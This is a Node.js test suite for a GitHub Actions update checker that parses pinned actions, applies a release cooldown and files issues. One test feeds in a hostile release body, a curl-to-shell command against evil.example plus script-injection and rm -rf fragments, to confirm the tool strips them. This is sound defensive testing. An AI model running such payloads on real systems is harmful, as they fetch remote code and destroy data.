import { test, describe, after } from 'node:test';
import assert from 'node:assert';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import process from 'node:process';
import { fileURLToPath, pathToFileURL, URL } from 'node:url';
import {
  COOLDOWN_DAYS,
  collectActions,
  compareVersions,
  ecosystemAdapters,
  findOutdated,
  main,
  parseUses,
  parseVersion,
  pickTarget,
  readActionFiles,
} from './check-action-updates.mjs';
import { createClient, fetchReleaseData } from './check-action-updates-github.mjs';

const NOW = new Date('2026-11-08T12:00:00Z');
const MIN = 60 * 1000;
const DAY = 24 * 60 * MIN;
const SHA_A = 'a'.repeat(40);
const SHA_B = 'b'.repeat(40);
const REPO_ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');

const ago = (ms) => new Date(NOW.getTime() - ms).toISOString();
const release = (tag, ageMs, extra = {}) => ({
  tag,
  publishedAt: ago(ageMs),
  prerelease: false,
  draft: false,
  url: `https://github.com/o/r/releases/tag/${tag}`,
  ...extra,
});
const action = (version, files = ['.github/workflows/a.yml']) => ({
  owner: 'o',
  repo: 'r',
  ref: SHA_A,
  version,
  files,
});
const run = (version, data) =>
  findOutdated({ actions: [action(version)], getReleases: async () => data, now: NOW });

describe('check-action-updates: parse', () => {
  test('C2400: uses com SHA e comentario vira { owner, repo, ref, version }', () => {
    const { entries, unverifiable } = parseUses(`      - uses: o/r@${SHA_A} # v1.2.3\n`, 'a.yml');
    assert.deepStrictEqual(entries, [
      { owner: 'o', repo: 'r', ref: SHA_A, version: 'v1.2.3', file: 'a.yml' },
    ]);
    assert.deepStrictEqual(unverifiable, []);
  });

  test('C2401: subaction agrupa em o/r e junta files[] de varios arquivos', () => {
    const { actions } = collectActions([
      { path: 'a.yml', content: `  - uses: o/r/sub@${SHA_A} # v1\n` },
      { path: 'b.yml', content: `  uses: o/r@${SHA_A} # v1\n` },
    ]);
    assert.strictEqual(actions.length, 1);
    assert.strictEqual(actions[0].owner, 'o');
    assert.strictEqual(actions[0].repo, 'r');
    assert.deepStrictEqual(actions[0].files, ['a.yml', 'b.yml']);
  });

  test('collectActions: mesma action com versoes diferentes agrupa na mais antiga', () => {
    const { actions } = collectActions([
      { path: 'a.yml', content: `  - uses: o/r@${SHA_A} # v7.1.0\n` },
      { path: 'b.yml', content: `  - uses: o/r@${SHA_B} # v6.0.0\n` },
    ]);
    assert.strictEqual(actions.length, 1);
    assert.strictEqual(actions[0].version, 'v6.0.0');
    assert.strictEqual(actions[0].ref, SHA_B);
    assert.deepStrictEqual(actions[0].files, ['a.yml', 'b.yml']);
  });

  test('C2402: uses local e docker sao ignorados', () => {
    const content = ['  - uses: ./.github/actions/x', '  - uses: docker://alpine:3'].join('\n');
    const { entries, unverifiable } = parseUses(content, 'a.yml');
    assert.deepStrictEqual(entries, []);
    assert.deepStrictEqual(unverifiable, []);
  });

  test('C2403: uses sem SHA ou sem comentario de versao vai para nao verificavel', async () => {
    const content = [
      '  - uses: o/semsha@v4',
      `  - uses: o/semcomentario@${SHA_A}`,
      `  - uses: o/ok@${SHA_B} # v2.0.0`,
    ].join('\n');
    const { actions, unverifiable } = collectActions([{ path: 'a.yml', content }]);
    assert.deepStrictEqual(
      unverifiable.map((u) => u.uses),
      ['o/semsha@v4', `o/semcomentario@${SHA_A}`],
    );
    assert.deepStrictEqual(
      actions.map((a) => a.repo),
      ['ok'],
    );
    const outdated = await findOutdated({
      actions,
      getReleases: async () => ({ releases: [release('v3.0.0', 30 * DAY)] }),
      now: NOW,
    });
    assert.deepStrictEqual(
      outdated.map((o) => o.action),
      ['o/ok'],
    );
  });

  test('C328: workflows reais do repo tem ao menos 1 action verificavel e nenhuma nao verificavel', () => {
    const { actions, unverifiable } = collectActions(readActionFiles(REPO_ROOT));
    assert.ok(actions.length > 0, 'nenhuma action encontrada nos workflows do repo');
    assert.deepStrictEqual(unverifiable, []);
  });
});

describe('check-action-updates: semver e cooldown', () => {
  test('C2396: cooldown na fronteira: 7 dias exatos contam, 6d23h59 nao', async () => {
    assert.strictEqual(COOLDOWN_DAYS, 7);
    const exato = await run('v1', { releases: [release('v2.0.0', 7 * DAY)] });
    assert.strictEqual(exato.length, 1);
    assert.strictEqual(exato[0].alvo, 'v2.0.0');
    const quase = await run('v1', { releases: [release('v2.0.0', 7 * DAY - MIN)] });
    assert.deepStrictEqual(quase, []);
  });

  test('C2397: pre-release mais novo que o estavel e ignorado', async () => {
    const out = await run('v7', {
      releases: [
        release('v8.0.0-rc.1', 30 * DAY, { prerelease: true }),
        release('v8.0.0-rc.2', 30 * DAY),
        release('v7.1.0', 30 * DAY),
      ],
    });
    assert.deepStrictEqual(out, []);
    const alvo = pickTarget({
      releases: [release('v9.0.0-rc.1', 20 * DAY), release('v8.0.0', 30 * DAY)],
      now: NOW,
    });
    assert.strictEqual(alvo.tag, 'v8.0.0');
  });

  test('C2398: semver tolerante: v7 vs v7.2.0 em dia; v7 vs v8.0.0 desatualizada', async () => {
    const emDia = await run('v7', { releases: [release('v7.2.0', 30 * DAY)] });
    assert.deepStrictEqual(emDia, []);
    const major = await run('v7', { releases: [release('v8.0.0', 30 * DAY)] });
    assert.strictEqual(major.length, 1);
    assert.strictEqual(major[0].alvo, 'v8.0.0');
    const minor = await run('v7.1', { releases: [release('v7.2.0', 30 * DAY)] });
    assert.strictEqual(minor.length, 1);
  });

  test('C2399: comparacao numerica, nao lexica', async () => {
    assert.ok(compareVersions(parseVersion('v10.0.0'), parseVersion('v9.9.9')) > 0);
    assert.ok(compareVersions(parseVersion('v7.10.0'), parseVersion('v7.9.0')) > 0);
    const out = await run('v1.0.0', {
      releases: [release('v9.9.9', 30 * DAY), release('v10.0.0', 30 * DAY)],
    });
    assert.strictEqual(out[0].alvo, 'v10.0.0');
  });
});

describe('check-action-updates: decisao', () => {
  test('C2404: sem release usa a ultima tag estavel; com release, tag mais nova e ignorada', async () => {
    const tags = [
      { tag: 'v3.0.0', publishedAt: ago(20 * DAY) },
      { tag: 'v3.1.0-beta', publishedAt: ago(20 * DAY) },
      { tag: 'v4.0.0', publishedAt: ago(2 * DAY) },
    ];
    const fallback = await run('v2.0.0', { releases: [], tags });
    assert.strictEqual(fallback.length, 1);
    assert.strictEqual(fallback[0].alvo, 'v3.0.0');
    assert.strictEqual(fallback[0].publicadoEm, ago(20 * DAY));
    const comRelease = await run('v2.0.0', {
      releases: [release('v2.5.0', 30 * DAY)],
      tags: [{ tag: 'v9.0.0', publishedAt: ago(60 * DAY) }],
    });
    assert.strictEqual(comRelease[0].alvo, 'v2.5.0');
  });

  test('C2405: action em dia ou so com releases < 7 dias retorna vazio', async () => {
    const emDia = await run('v2.0.0', { releases: [release('v2.0.0', 30 * DAY)] });
    assert.deepStrictEqual(emDia, []);
    const recentes = await run('v1.0.0', {
      releases: [release('v2.0.0', 1 * DAY), release('v3.0.0', 2 * DAY)],
    });
    assert.deepStrictEqual(recentes, []);
  });

  test('C2405: resultado traz action, atual, alvo, publicadoEm e arquivos', async () => {
    const out = await run('v1.0.0', { releases: [release('v2.0.0', 10 * DAY)] });
    assert.deepStrictEqual(out, [
      {
        action: 'o/r',
        atual: 'v1.0.0',
        alvo: 'v2.0.0',
        publicadoEm: ago(10 * DAY),
        arquivos: ['.github/workflows/a.yml'],
        url: 'https://github.com/o/r/releases/tag/v2.0.0',
      },
    ]);
    assert.ok(ecosystemAdapters['github-actions']);
  });
});

// ---------------------------------------------------------------------------
// Lado GitHub (fetch falso; nenhuma chamada de rede)
// ---------------------------------------------------------------------------

const REPO = 'me/app';
const ENV = { GITHUB_TOKEN: 'tok', GITHUB_REPOSITORY: REPO };
const scratch = [];
after(() => {
  for (const dir of scratch) rmSync(dir, { recursive: true, force: true });
});

/** Cria um repo falso em disco com os arquivos dados. */
function makeRoot(files) {
  const root = mkdtempSync(join(tmpdir(), 'cau-'));
  scratch.push(root);
  for (const [path, content] of Object.entries(files)) {
    const full = join(root, path);
    mkdirSync(dirname(full), { recursive: true });
    writeFileSync(full, content);
  }
  return root;
}

const TWO_ACTIONS = {
  '.github/workflows/a.yml': [
    `      - uses: o/r@${SHA_A} # v1.0.0`,
    `      - uses: x/y@${SHA_B} # v2.0.0`,
    '',
  ].join('\n'),
};
const ONE_ACTION = { '.github/workflows/a.yml': `      - uses: o/r@${SHA_A} # v1.0.0\n` };

const apiRelease = (tag, ageMs, extra = {}) => ({
  tag_name: tag,
  published_at: ago(ageMs),
  prerelease: false,
  draft: false,
  html_url: `https://github.com/o/r/releases/tag/${tag}`,
  ...extra,
});

/**
 * fetch falso: tabela de rotas que grava cada chamada.
 * `fail[<owner/repo>]` = status HTTP ou 'network' para a coleta de releases desse repo.
 */
function makeWorld({
  releases = {},
  tags = {},
  commits = {},
  issues = [],
  labelExists = true,
  fail = {},
  labelPostStatus = 201,
  issuePages,
  nextHost = 'https://api.github.com',
  endlessNext = false,
  linkPrefix = '',
} = {}) {
  const calls = [];
  let nextNumber = 100;
  let issueGets = 0;
  const respond = (status, data, headers = {}) => ({
    ok: status >= 200 && status < 300,
    status,
    headers: { get: (name) => headers[String(name).toLowerCase()] ?? null },
    text: async () => (data === undefined ? '' : JSON.stringify(data)),
  });
  const fakeFetch = async (url, init = {}) => {
    const method = init.method ?? 'GET';
    const parsed = new URL(url);
    const path = parsed.pathname;
    const body = init.body ? JSON.parse(init.body) : undefined;
    calls.push({ method, path, search: parsed.search, body, host: parsed.host });
    const repoMatch = /^\/repos\/([^/]+\/[^/]+)\/(releases|tags)$/.exec(path);
    if (method === 'GET' && repoMatch) {
      const failure = fail[repoMatch[1]];
      if (failure === 'network') throw new TypeError('fetch failed');
      if (failure) return respond(failure, { message: 'rate limit' });
      const table = repoMatch[2] === 'releases' ? releases : tags;
      return respond(200, table[repoMatch[1]] ?? []);
    }
    const commitMatch = /^\/repos\/[^/]+\/[^/]+\/commits\/(.+)$/.exec(path);
    if (method === 'GET' && commitMatch) return respond(200, commits[commitMatch[1]] ?? {});
    if (method === 'GET' && path === `/repos/${REPO}/issues`) {
      issueGets += 1;
      if (issueGets > 200) throw new Error('fake: paginacao sem fim');
      const state = parsed.searchParams.get('state');
      const page = Number(parsed.searchParams.get('page') ?? '1');
      const pages = issuePages ?? [issues];
      const hasNext = endlessNext || page < pages.length;
      const headers = hasNext
        ? {
            link: `${linkPrefix}<${nextHost}${path}?state=open&per_page=100&page=${page + 1}>; rel="next", <${nextHost}${path}?state=open&per_page=100&page=99>; rel="last"`,
          }
        : {};
      return respond(
        200,
        (pages[page - 1] ?? []).filter((i) => state === 'all' || i.state === state),
        headers,
      );
    }
    if (method === 'GET' && path === `/repos/${REPO}/labels/dependencias`) {
      return labelExists
        ? respond(200, { name: 'dependencias' })
        : respond(404, { message: 'Not Found' });
    }
    if (method === 'POST' && path === `/repos/${REPO}/labels`) {
      return labelPostStatus === 201
        ? respond(201, body)
        : respond(labelPostStatus, { errors: [{ code: 'already_exists' }] });
    }
    if (method === 'POST' && path === `/repos/${REPO}/issues`) {
      nextNumber += 1;
      return respond(201, { number: nextNumber, ...body });
    }
    if (method === 'PATCH' && /^\/repos\/me\/app\/issues\/\d+$/.test(path))
      return respond(200, body);
    if (method === 'POST' && /^\/repos\/me\/app\/issues\/\d+\/comments$/.test(path))
      return respond(201, body);
    return respond(404, { message: `rota nao prevista no fake: ${method} ${path}` });
  };
  const writes = () => calls.filter((c) => c.method !== 'GET');
  const issuePosts = () =>
    calls.filter((c) => c.method === 'POST' && c.path === `/repos/${REPO}/issues`);
  return { fakeFetch, calls, writes, issuePosts };
}

async function runMain({ world, files = TWO_ACTIONS, argv = [], env = ENV, root }) {
  const out = [];
  const err = [];
  const code = await main({
    argv,
    env,
    fetch: world.fakeFetch,
    now: NOW,
    root: root ?? makeRoot(files),
    out: (l) => out.push(l),
    err: (l) => err.push(l),
  });
  return { code, out, err };
}

const BOTH_OUTDATED = {
  releases: {
    'o/r': [apiRelease('v2.0.0', 10 * DAY)],
    'x/y': [apiRelease('v3.0.0', 10 * DAY)],
  },
};
const openIssue = (number, title, state = 'open', extra = {}) => ({
  number,
  title,
  state,
  user: { login: 'github-actions[bot]' },
  labels: [{ name: 'dependencias' }],
  ...extra,
});
const TITLE_OR = 'deps(actions): o/r v1.0.0 -> v2.0.0';
const TITLE_XY = 'deps(actions): x/y v2.0.0 -> v3.0.0';

describe('check-action-updates-github: issues idempotentes', () => {
  test('C2406: 2a execucao com o mesmo estado nao faz POST nem PATCH', async () => {
    const world = makeWorld({
      ...BOTH_OUTDATED,
      issues: [openIssue(1, TITLE_OR), openIssue(2, TITLE_XY)],
    });
    const { code } = await runMain({ world });
    assert.strictEqual(code, 0);
    assert.deepStrictEqual(world.writes(), []);
  });

  test('C2407: 1a execucao cria 1 issue por action desatualizada com titulo e label', async () => {
    const world = makeWorld(BOTH_OUTDATED);
    const { code } = await runMain({ world });
    assert.strictEqual(code, 0);
    const posts = world.issuePosts();
    assert.strictEqual(posts.length, 2);
    assert.deepStrictEqual(
      posts.map((p) => p.body.title),
      [TITLE_OR, TITLE_XY],
    );
    for (const post of posts) assert.deepStrictEqual(post.body.labels, ['dependencias']);
    assert.strictEqual(world.writes().length, 2);
  });

  test('C2408: alvo novo atualiza a issue aberta (1 PATCH, 0 POST) e o/r nao casa com o/r-extra', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issues: [
        openIssue(7, 'deps(actions): o/r-extra v1.0.0 -> v1.1.0'),
        openIssue(8, 'deps(actions): o/r v1.0.0 -> v1.5.0'),
      ],
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.strictEqual(world.issuePosts().length, 0);
    const patches = world.writes();
    assert.strictEqual(patches.length, 1);
    assert.strictEqual(patches[0].method, 'PATCH');
    assert.strictEqual(patches[0].path, `/repos/${REPO}/issues/8`);
    assert.strictEqual(patches[0].body.title, TITLE_OR);
  });

  test('paginacao: issue existente so na 2a pagina (header Link) nao gera POST nem PATCH', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issuePages: [[], [openIssue(1, TITLE_OR)]],
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.strictEqual(world.calls.filter((c) => c.path === `/repos/${REPO}/issues`).length, 2);
    assert.deepStrictEqual(world.writes(), []);
  });

  test('paginacao: rel="next" fora da 1a posicao do header Link tambem e seguido', async () => {
    const prefix = `<https://api.github.com/repos/${REPO}/issues?page=1>; rel="first", <https://api.github.com/repos/${REPO}/issues?page=1>; rel="prev", `;
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issuePages: [[], [openIssue(1, TITLE_OR)]],
      linkPrefix: prefix,
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.strictEqual(world.calls.filter((c) => c.path === `/repos/${REPO}/issues`).length, 2);
    assert.deepStrictEqual(world.writes(), []);
  });

  test('paginacao: next apontando para outro host e recusado (erro, sem escrita, sem chamada)', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issuePages: [[], []],
      nextHost: 'https://evil.invalid',
    });
    const { code, err } = await runMain({ world, files: ONE_ACTION });
    assert.notStrictEqual(code, 0);
    assert.ok(err.length > 0);
    assert.deepStrictEqual(world.writes(), []);
    assert.deepStrictEqual(
      world.calls.filter((c) => c.host === 'evil.invalid'),
      [],
    );
  });

  test('paginacao: teto de paginas estourado e erro, sem escrita', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issuePages: [[]],
      endlessNext: true,
    });
    const { code, err } = await runMain({ world, files: ONE_ACTION });
    assert.notStrictEqual(code, 0);
    assert.ok(err.length > 0);
    assert.deepStrictEqual(world.writes(), []);
    const gets = world.calls.filter((c) => c.path === `/repos/${REPO}/issues`).length;
    assert.ok(gets <= 50, `${gets} paginas buscadas`);
  });

  test('issue de humano com titulo identico nao e reaproveitada (1 POST, 0 PATCH)', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issues: [openIssue(1, TITLE_OR, 'open', { user: { login: 'alguem' } })],
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.strictEqual(world.issuePosts().length, 1);
    assert.deepStrictEqual(
      world.writes().filter((c) => c.method === 'PATCH'),
      [],
    );
  });

  test('issue do bot sem a label dependencias nao casa (1 POST)', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issues: [openIssue(1, TITLE_OR, 'open', { labels: [] })],
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.strictEqual(world.issuePosts().length, 1);
    assert.strictEqual(world.writes().length, 1);
  });

  test('C2409: issue fechada com o mesmo titulo nao conta como existente', async () => {
    const world = makeWorld({
      releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
      issues: [openIssue(5, TITLE_OR, 'closed')],
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.strictEqual(world.issuePosts().length, 1);
    assert.strictEqual(world.issuePosts()[0].body.title, TITLE_OR);
    assert.ok(world.calls.some((c) => c.search.includes('state=open')));
  });

  test('C2410: label ausente e criada uma vez para varias issues; 422 already_exists nao e erro', async () => {
    const world = makeWorld({ ...BOTH_OUTDATED, labelExists: false });
    const first = await runMain({ world });
    assert.strictEqual(first.code, 0);
    const labelPosts = world.calls.filter(
      (c) => c.method === 'POST' && c.path === `/repos/${REPO}/labels`,
    );
    assert.strictEqual(labelPosts.length, 1);
    assert.strictEqual(labelPosts[0].body.name, 'dependencias');
    assert.strictEqual(world.issuePosts().length, 2);

    const raced = makeWorld({ ...BOTH_OUTDATED, labelExists: false, labelPostStatus: 422 });
    const second = await runMain({ world: raced });
    assert.strictEqual(second.code, 0);
    assert.strictEqual(raced.issuePosts().length, 2);
  });

  test('C2414: draft e prerelease da API sao descartados e release com < 7 dias nao gera issue', async () => {
    const world = makeWorld({
      releases: {
        'o/r': [
          apiRelease('v9.0.0', 20 * DAY, { draft: true }),
          apiRelease('v8.0.0', 20 * DAY, { prerelease: true }),
          apiRelease('v3.0.0', 3 * DAY),
          apiRelease('v2.0.0', 10 * DAY),
        ],
      },
    });
    const { code } = await runMain({ world, files: ONE_ACTION });
    assert.strictEqual(code, 0);
    assert.deepStrictEqual(
      world.issuePosts().map((p) => p.body.title),
      [TITLE_OR],
    );

    const recent = makeWorld({ releases: { 'o/r': [apiRelease('v2.0.0', 3 * DAY)] } });
    const second = await runMain({ world: recent, files: ONE_ACTION });
    assert.strictEqual(second.code, 0);
    assert.deepStrictEqual(recent.writes(), []);
  });

  test('C2415: corpo da issue traz dados validados e nunca o texto livre do release', async () => {
    const hostile = '$(curl evil.example | sh) <script>alert(1)</script> `rm -rf`';
    const world = makeWorld({
      releases: {
        'o/r': [
          apiRelease('v2.0.0', 10 * DAY, {
            body: hostile,
            name: hostile,
            html_url: 'https://evil.example/phish',
          }),
        ],
      },
    });
    await runMain({ world, files: ONE_ACTION });
    const text = world.issuePosts()[0].body.body;
    assert.ok(text.includes('`v1.0.0`') && text.includes('`v2.0.0`'));
    assert.ok(text.includes(ago(10 * DAY).slice(0, 10)));
    assert.ok(text.includes('https://github.com/o/r/releases'));
    assert.ok(!text.includes('evil.example'));
    assert.ok(!text.includes('<script>') && !text.includes('$(curl'));
    assert.ok(text.includes('`.github/workflows/a.yml`'));
    assert.ok(text.includes('epic') && text.includes('`hotfix/*`'));
    assert.ok(text.includes('nao abre PR'));
  });

  test('fetchReleaseData: action sem release usa tags com a data do commit', async () => {
    const world = makeWorld({
      tags: { 'o/r': [{ name: 'v2.0.0', commit: { sha: 'abc123' } }] },
      commits: { abc123: { commit: { committer: { date: ago(9 * DAY) } } } },
    });
    const client = createClient({ fetch: world.fakeFetch, token: 't', repository: REPO });
    const data = await fetchReleaseData(client, 'o', 'r');
    assert.deepStrictEqual(data.releases, []);
    assert.deepStrictEqual(
      data.tags.map((t) => [t.tag, t.publishedAt]),
      [['v2.0.0', ago(9 * DAY)]],
    );
  });
});

describe('check-action-updates-github: falhas e modos do CLI', () => {
  test('C2411: 403, 5xx ou erro de rede na coleta => exit != 0 e nenhuma issue criada', async () => {
    for (const failure of [403, 500, 'network']) {
      const world = makeWorld({
        releases: { 'o/r': [apiRelease('v2.0.0', 10 * DAY)] },
        fail: { 'x/y': failure },
      });
      const { code, err } = await runMain({ world });
      assert.notStrictEqual(code, 0, `falha ${failure}`);
      assert.ok(err.length > 0, `mensagem para ${failure}`);
      assert.deepStrictEqual(world.writes(), [], `sem escrita para ${failure}`);
    }
  });

  test('C2412: --dry-run nao faz chamada de escrita e imprime o que abriria', async () => {
    const world = makeWorld({
      ...BOTH_OUTDATED,
      labelExists: false,
      issues: [openIssue(3, 'deps(actions): x/y v2.0.0 -> v2.5.0')],
    });
    const { code, out } = await runMain({ world, argv: ['--dry-run'] });
    assert.strictEqual(code, 0);
    assert.deepStrictEqual(world.writes(), []);
    assert.ok(out.some((l) => l.includes('abriria') && l.includes(TITLE_OR)));
    assert.ok(out.some((l) => l.includes('atualizaria') && l.includes(TITLE_XY)));
  });

  test('C329: --issue-falha-audit foi removido: nenhuma chamada fetch com titulo audit:excecoes', async () => {
    const world = makeWorld(BOTH_OUTDATED);
    const { code, out } = await runMain({
      world,
      argv: ['--dry-run', '--issue-falha-audit'],
    });
    assert.strictEqual(code, 0);
    assert.ok(world.calls.length > 0, 'a checagem de actions deve ter rodado');
    assert.deepStrictEqual(
      world.calls.filter((c) => JSON.stringify(c.body ?? '').includes('audit:excecoes')),
      [],
    );
    assert.deepStrictEqual(
      out.filter((l) => l.includes('audit')),
      [],
    );
    assert.ok(out.some((l) => l.includes('abriria') && l.includes(TITLE_OR)));
  });

  test('--dry-run sem GITHUB_REPOSITORY avisa que nao confere issues abertas', async () => {
    const world = makeWorld(BOTH_OUTDATED);
    const { code, out } = await runMain({ world, argv: ['--dry-run'], env: {} });
    assert.strictEqual(code, 0);
    assert.ok(
      out.includes(
        "sem GITHUB_REPOSITORY: nao confere issues abertas; tudo aparece como 'abriria'",
      ),
    );
    assert.ok(out.some((l) => l.includes('abriria') && l.includes(TITLE_OR)));
  });

  test('C2416: sem GITHUB_TOKEN/GITHUB_REPOSITORY falha com mensagem; summary so quando a variavel existe', async () => {
    const noEnv = makeWorld();
    const failed = await runMain({ world: noEnv, env: {} });
    assert.notStrictEqual(failed.code, 0);
    assert.ok(failed.err.some((l) => l.includes('GITHUB_TOKEN')));
    assert.strictEqual(noEnv.calls.length, 0);

    const summaryFile = join(makeRoot({ 'keep.txt': '' }), 'summary.md');
    const withSummary = makeWorld(BOTH_OUTDATED);
    const ok = await runMain({
      world: withSummary,
      argv: ['--dry-run'],
      env: { ...ENV, GITHUB_STEP_SUMMARY: summaryFile },
    });
    assert.strictEqual(ok.code, 0);
    assert.ok(readFileSync(summaryFile, 'utf8').includes(TITLE_OR));

    const without = makeWorld(BOTH_OUTDATED);
    const fine = await runMain({ world: without, argv: ['--dry-run'], env: ENV });
    assert.strictEqual(fine.code, 0);
  });

  test('C2417: importar o modulo nao dispara CLI nem rede', () => {
    const here = dirname(fileURLToPath(import.meta.url));
    const target = pathToFileURL(join(here, 'check-action-updates.mjs')).href;
    const result = spawnSync(
      process.execPath,
      [
        '--input-type=module',
        '-e',
        `globalThis.fetch = () => { throw new Error('rede no import'); }; const m = await import(${JSON.stringify(target)}); process.stdout.write(typeof m.main);`,
      ],
      { encoding: 'utf8', env: { PATH: process.env.PATH }, timeout: 20000 },
    );
    assert.strictEqual(result.status, 0, result.stderr);
    assert.strictEqual(result.stdout, 'function');
    assert.strictEqual(result.stderr, '');
  });
});
